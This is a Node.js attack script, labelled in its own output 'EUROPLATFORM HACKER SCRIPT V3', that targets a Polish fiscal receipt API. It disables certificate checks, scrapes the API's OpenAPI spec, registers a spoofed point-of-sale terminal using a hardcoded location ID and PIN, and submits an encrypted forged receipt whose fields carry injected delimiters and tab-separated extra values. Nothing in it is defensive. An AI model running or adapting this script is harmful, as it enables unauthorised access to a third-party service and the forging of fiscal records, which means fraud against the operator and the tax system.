const https = require('https');
const crypto = require('crypto');

// === KONFIGURACJA ===
const EDGE_API_HOST = 'edge-api.europlatform.pl';
const LOCATION_ID = 36499;
const PIN = '399975';
const POS_NUM = Math.floor(Math.random() * 800) + 100;

const LOCATION_STR = LOCATION_ID.toString().padStart(6, '0');
const POS_STR = POS_NUM.toString().padStart(4, '0');
const MPUID = `67677300000000${LOCATION_STR}${POS_STR}`;

console.log('=== EUROPLATFORM HACKER SCRIPT V3 ===');
console.log(`Target: ${EDGE_API_HOST}`);
console.log(`MPUID: ${MPUID}`);

// === FUNKCJE POMOCNICZE ===

function request(path, method, body, headers = {}) {
    return new Promise((resolve, reject) => {
        const options = {
            hostname: EDGE_API_HOST,
            port: 443,
            path: path,
            method: method,
            headers: {
                'Content-Type': 'application/json',
                ...headers
            },
            rejectUnauthorized: false
        };

        const req = https.request(options, (res) => {
            let data = '';
            res.on('data', chunk => data += chunk);
            res.on('end', () => {
                try {
                    if (data.trim().startsWith('{') || data.trim().startsWith('[')) {
                        resolve({ status: res.statusCode, body: JSON.parse(data), raw: data });
                    } else {
                        resolve({ status: res.statusCode, body: data, raw: data });
                    }
                } catch (e) {
                    resolve({ status: res.statusCode, body: data, raw: data });
                }
            });
        });

        req.on('error', reject);
        if (body) req.write(typeof body === 'string' ? body : JSON.stringify(body));
        req.end();
    });
}

function hexToBytes(hex) {
    const bytes = [];
    for (let c = 0; c < hex.length; c += 2)
        bytes.push(parseInt(hex.substr(c, 2), 16));
    return Buffer.from(bytes);
}

function encrypt(text, keyHex) {
    const key = hexToBytes(keyHex);
    const iv = Buffer.alloc(16, 0);
    const cipher = crypto.createCipheriv('aes-256-cbc', key, iv);
    let encrypted = cipher.update(text, 'utf8', 'base64');
    encrypted += cipher.final('base64');
    return encrypted;
}

function decrypt(encryptedBase64, keyHex) {
    const key = hexToBytes(keyHex);
    const iv = Buffer.alloc(16, 0);
    const decipher = crypto.createDecipheriv('aes-256-cbc', key, iv);
    let decrypted = decipher.update(encryptedBase64, 'base64', 'utf8');
    decrypted += decipher.final('utf8');
    return decrypted;
}

// === GŁÓWNA LOGIKA ===

async function run() {
    try {
        // 0. ODKRYWANIE API (OpenAPI)
        console.log('\n[0] Pobieranie dokumentacji API (OpenAPI)...');
        const apiSpec = await request('/openapi.json', 'GET');
        
        let receiptEndpoint = '/v2/pos/online/receipts/send_receipt'; // Default fallback
        
        if (apiSpec.status === 200 && apiSpec.body.paths) {
            console.log('✅ Pobranno dokumentację API!');
            const paths = Object.keys(apiSpec.body.paths);
            console.log(`    Znaleziono ${paths.length} endpointów.`);
            
            // Szukaj endpointu receipt
            const found = paths.find(p => p.includes('receipt') && p.includes('send'));
            if (found) {
                console.log(`✅ ZNALEZIONO ENDPOINT PARAGONÓW: ${found}`);
                receiptEndpoint = found;
            } else {
                console.log('⚠️ Nie znaleziono endpointu "send_receipt", szukam "receipt"...');
                const anyReceipt = paths.filter(p => p.includes('receipt'));
                console.log('    Kandydaci:', anyReceipt);
                if (anyReceipt.length > 0) receiptEndpoint = anyReceipt[0];
            }
        } else {
            console.log('⚠️ Nie udało się pobrać OpenAPI, używam domyślnego endpointu.');
        }

        // 1. REJESTRACJA
        console.log('\n[1] Rejestracja...');
        const regRes = await request('/v2/auth/registration', 'POST', {
            mp_vendor_code: "CCI",
            mpuid: MPUID,
            location_id: LOCATION_ID,
            source: "rad3",
            pin: PIN
        });

        if (regRes.status !== 200 && regRes.status !== 201) {
            console.error('❌ Błąd rejestracji:', regRes.body);
            return;
        }

        const token = regRes.body.token;
        const cryptoKey = regRes.body.crypto_key;
        console.log('✅ Zarejestrowano pomyślnie!');

        // 2. TWORZENIE PARAGONU
        console.log('\n[2] Wysyłanie paragonu...');
        const now = new Date();
        const dateStr = now.toISOString().slice(0, 10).replace(/-/g, '.');
        const timeStr = now.toTimeString().slice(0, 8);
        const receiptNo = Math.floor(Math.random() * 10000).toString();
        
        const receiptPayload = {
            terminalUniqueNumber: MPUID,
            radId: MPUID,
            receiptDetails: [{
                isReturn: false,
                totalPositions: "1",
                isCancelled: false,
                quantity: "1.0000",
                timestampDate: dateStr,
                vat: "A",
                timestampTime: timeStr,
                discount: "0.00",
                isPackage: false,
                prodCode: "123",
                prodBarcode: "5901234567890",
                price: "1.23",
                prodName: "TEST HACKER{=}szt{=}0{=}23.00",
                currency: "PLN",
                position: "1",
                value: "1.23",
                receiptNumber: receiptNo,
                group: "1"
            }],
            receipt: [{
                totalPositions: "1",
                dailyReportNumber: "1",
                timestampDate: dateStr,
                timestampTime: timeStr,
                printerId: "HACKER-PRINTER",
                printoutNumber: receiptNo,
                currency: `PLN\t2\tkasjer\tPLN 0 1.23\t`,
                fiscalization: "true",
                value: "1.23",
                cash: "1.23",
                receiptNumber: receiptNo,
                cardNumber: ""
            }]
        };

        const encryptedPayload = encrypt(JSON.stringify(receiptPayload), cryptoKey);

        const sendRes = await request(receiptEndpoint, 'POST', encryptedPayload, {
            'Authorization': `Bearer ${token}`,
            'Content-Type': 'application/text'
        });

        console.log(`    Status: ${sendRes.status}`);
        
        if (sendRes.status === 200) {
            try {
                let result;
                if (typeof sendRes.body === 'string' && !sendRes.body.startsWith('{')) {
                    const decrypted = decrypt(sendRes.body, cryptoKey);
                    result = JSON.parse(decrypted);
                } else {
                    result = sendRes.body;
                }
                console.log('✅ ODPOWIEDŹ:', JSON.stringify(result, null, 2));
            } catch (e) {
                console.log('Raw:', sendRes.raw);
            }
        } else {
            console.log('❌ Błąd:', sendRes.body);
        }

    } catch (e) {
        console.error('❌ Błąd:', e);
    }
}

run();
